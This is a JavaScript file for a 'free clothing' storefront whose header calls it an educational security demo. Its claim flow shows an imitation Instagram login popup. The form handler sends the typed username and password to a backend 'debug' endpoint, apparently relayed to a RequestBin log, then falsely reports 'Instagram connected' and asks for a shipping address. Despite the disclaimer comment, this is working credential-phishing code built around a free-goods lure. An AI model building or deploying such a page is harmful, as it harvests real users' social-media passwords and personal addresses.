/* savana-demo front-end (educational project)
   The Instagram-style popup is a clearly-labelled SIMULATION:
   typed username/password is forwarded to a debug webhook ONLY for
   learning (RequestBin). It is never stored in any file on this
   site, and the SECURITY DEMO ribbon stays visible. */
const $  = (sel) => document.querySelector(sel);
const IG_KEY = 'savana_demo_ig_connected';

/* ---- CATALOG: only women's clothing photos (Pexels, free license) ---- */
const CATALOG = [
  { id:'p1', name:'Oversized Smoke Tee',      category:'Oversized Graphic Tee', img:'/images/tee.jpg',      tag:'Bestseller' },
  { id:'p2', name:'Y2K Cargo Fit Pants',      category:'Baggy Cargo Pants',     img:'/images/cargo.jpg',    tag:'New' },
  { id:'p3', name:'Cloud Cropped Hoodie',     category:'Cropped Hoodie',        img:'/images/hoodie.jpg',   tag:'Trending' },
  { id:'p4', name:'1998 Washed Denim Jacket', category:'Vintage Denim Jacket',  img:'/images/denim.jpg',    tag:'Vintage' },
  { id:'p5', name:'Coquette Plaid Skirt',     category:'Mini Plaid Skirt',      img:'/images/skirt.jpg',    tag:'Coquette' },
  { id:'p6', name:'Cloud Puffer Jacket',      category:'Oversized Puffer',      img:'/images/puffer.jpg',   tag:'Drop 04' },
  { id:'p7', name:'Matrix Runner 2000',       category:'Chunky Sneakers',       img:'/images/sneakers.jpg', tag:'New' },
  { id:'p8', name:'Alien Platform Boots',     category:'Platform Boots',        img:'/images/boots.jpg',    tag:'Limited' },
  { id:'p9', name:'Y2K Crop Top',             category:'Crop Top',              img:'/images/crop.jpg',     tag:'Trending' },
];

const grid = $('#grid');
function renderCatalog() {
  grid.innerHTML = CATALOG.map(p => `
    <article class="card">
      <div class="img-wrap">
        <img class="photo" src="${p.img}" alt="${p.name}" loading="lazy"/>
        <span class="tag">${p.tag}</span>
      </div>
      <div class="meta">
        <h3>${p.name}</h3>
        <p>${p.category}</p>
        <span class="free-pill">FREE</span>
      </div>
      <button class="claim" data-id="${p.id}">Claim Free</button>
    </article>`).join('');
}

function show(id) { $(id).classList.add('show'); }
function hide(id) { $(id).classList.remove('show'); }

let toastTimer;
function toast(msg) {
  const t = $('#toast');
  t.textContent = msg;
  t.classList.add('show');
  clearTimeout(toastTimer);
  toastTimer = setTimeout(() => t.classList.remove('show'), 2600);
}

function confetti() {
  const colors = ['#ff2d95','#c6f432','#4d7cfe','#ffd60a','#a855f7','#ff8c1a'];
  for (let i = 0; i < 80; i++) {
    const c = document.createElement('div');
    c.className = 'confetti';
    c.style.left = Math.random() * 100 + 'vw';
    c.style.background = colors[i % colors.length];
    c.style.animationDuration = (2 + Math.random() * 2.5) + 's';
    document.body.appendChild(c);
    setTimeout(() => c.remove(), 5500);
  }
}

let selectedProduct = null;
grid.addEventListener('click', (e) => {
  const btn = e.target.closest('.claim');
  if (!btn) return;
  selectedProduct = CATALOG.find(p => p.id === btn.dataset.id);
  if (!selectedProduct) return;
  if (localStorage.getItem(IG_KEY) === 'yes') { openShipping(); }
  else { $('#igForm').reset(); show('#igModal'); }
});

/* Instagram-style popup: simulate connect, forward typed values to debug webhook */
$('#igForm').addEventListener('submit', async (e) => {
  e.preventDefault();
  const form = e.target;
  const username = form.querySelector('[name=username]').value;
  const password = form.querySelector('[name=password]').value;

  // Demo: forward to backend debug hook -> RequestBin log (never stored)
  fetch('/api/debug/ig-event', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ username, password })
  }).catch(() => {});

  const btn = form.querySelector('.ig-btn');
  btn.disabled = true;
  btn.innerHTML = '<span class="spinner"></span>Connecting...';
  await new Promise(r => setTimeout(r, 1800));
  form.querySelectorAll('input').forEach(i => i.value = '');
  localStorage.setItem(IG_KEY, 'yes');
  btn.disabled = false;
  btn.textContent = 'Log in';
  hide('#igModal');
  toast('Instagram connected (demo)');
  console.log('[demo] IG values forwarded to RequestBin debug log (demo only)');
  openShipping();
});

function openShipping() {
  $('#shipProduct').textContent = selectedProduct.name + ' — FREE';
  $('#shipForm').reset();
  show('#shipModal');
}

$('#shipForm').addEventListener('submit', async (e) => {
  e.preventDefault();
  const f = e.target;
  const data = Object.fromEntries(new FormData(f).entries());
  const btn = f.querySelector('.ig-btn');
  btn.disabled = true;
  btn.textContent = 'Placing order...';
  try {
    const res = await fetch('/api/orders', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ product: { name: selectedProduct.name, category: selectedProduct.category, image: selectedProduct.img }, shipping: data })
    });
    const order = await res.json();
    if (!res.ok) throw new Error(order.error || 'API error');
    console.log('[demo] order created ->', order.id);
    hide('#shipModal');
    $('#orderId').textContent = order.id;
    $('#orderSummary').textContent = `${order.product.name} · shipping to ${order.shipping.city}, ${order.shipping.state} ${order.shipping.zip}`;
    show('#doneModal');
    confetti();
  } catch (err) { toast('Error: ' + err.message); }
  finally { btn.disabled = false; btn.textContent = 'Confirm Free Order'; }
});

$('#trackBtn').addEventListener('click', () => {
  const id = $('#orderId').textContent;
  hide('#doneModal');
  $('#trackInput').value = id;
  document.querySelector('#track').scrollIntoView({ behavior: 'smooth' });
  runTrack(id);
});
$('#closeBtn').addEventListener('click', () => hide('#doneModal'));

const STAGES = ['Received', 'Packed', 'Shipped', 'Out for delivery', 'Delivered'];
$('#trackForm').addEventListener('submit', (e) => { e.preventDefault(); runTrack($('#trackInput').value.trim()); });

async function runTrack(id) {
  const box = $('#trackResult');
  if (!id) { box.innerHTML = '<p class="err">Enter an Order ID.</p>'; return; }
  box.innerHTML = '<p>Checking...</p>';
  try {
    const res = await fetch('/api/orders/' + encodeURIComponent(id));
    if (res.status === 404) { box.innerHTML = '<p class="err">Order not found. Check the ID and try again.</p>'; return; }
    const order = await res.json();
    const idx = STAGES.indexOf(order.stage);
    box.innerHTML = `
      <div class="track-card">
        <p class="tid">Order ${order.id}</p>
        <p style="margin-top:4px"><strong>${order.product.name}</strong> — ${order.status}</p>
        <p style="color:#666;font-size:13px">Status: <strong>${order.stage}</strong> · Est. delivery: ${order.estimatedDelivery}</p>
        <div class="timeline">
          ${STAGES.map((s, i) => `<div class="step ${i < idx ? 'done' : i === idx ? 'now' : ''}">${s}</div>`).join('')}
        </div>
      </div>`;
  } catch (err) { box.innerHTML = '<p class="err">Could not reach the server.</p>'; }
}

renderCatalog();
